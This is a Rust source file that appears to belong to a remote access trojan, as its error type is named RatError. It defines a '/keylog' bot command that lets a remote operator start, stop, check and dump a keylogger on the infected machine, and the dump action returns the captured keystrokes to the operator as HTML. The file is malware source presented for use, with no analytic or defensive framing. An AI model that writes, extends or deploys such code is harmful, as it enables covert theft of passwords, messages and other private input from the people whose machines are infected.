use crate::base::{CommandContext, IBotCommand};
use async_trait::async_trait;
use core_crate::models::{CommandRequest, CommandResponse};

pub struct KeylogCommand;

#[async_trait]
impl IBotCommand for KeylogCommand {
    fn name(&self) -> &'static str {
        "keylog"
    }

    fn description(&self) -> &'static str {
        "Controls the keylogger. Usage: /keylog <start|stop|dump|status>"
    }

    async fn execute(&self, request: &CommandRequest, ctx: &CommandContext) -> core_crate::error::Result<CommandResponse> {
        if !ctx.config.keylogger_enabled {
            return Ok(CommandResponse::error("Keylogger is disabled in the configuration."));
        }
        if request.args.is_empty() {
            return Err(core_crate::error::RatError::CommandFailed("Missing argument. Usage: /keylog <start|stop|dump|status>".to_string()));
        }

        let action = request.args[0].to_lowercase();

        match action.as_str() {
            "start" => {
                ctx.keylogger.start().await?;
                Ok(CommandResponse::success("Keylogger started."))
            }
            "stop" => {
                ctx.keylogger.stop().await?;
                Ok(CommandResponse::success("Keylogger stopped."))
            }
            "dump" => {
                let logs = ctx.keylogger.dump().await?;
                let safe_logs = logs.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
                Ok(CommandResponse::success_html(format!("<b>Keylogs:</b>\n<pre><code>{}</code></pre>", safe_logs)))
            }
            "status" => {
                let is_running = ctx.keylogger.is_running().await?;
                Ok(CommandResponse::success(format!("Keylogger is currently running: {}", is_running)))
            }
            _ => {
                Err(core_crate::error::RatError::CommandFailed("Unknown action. Valid actions: start, stop, dump, status.".to_string()))
            }
        }
    }
}
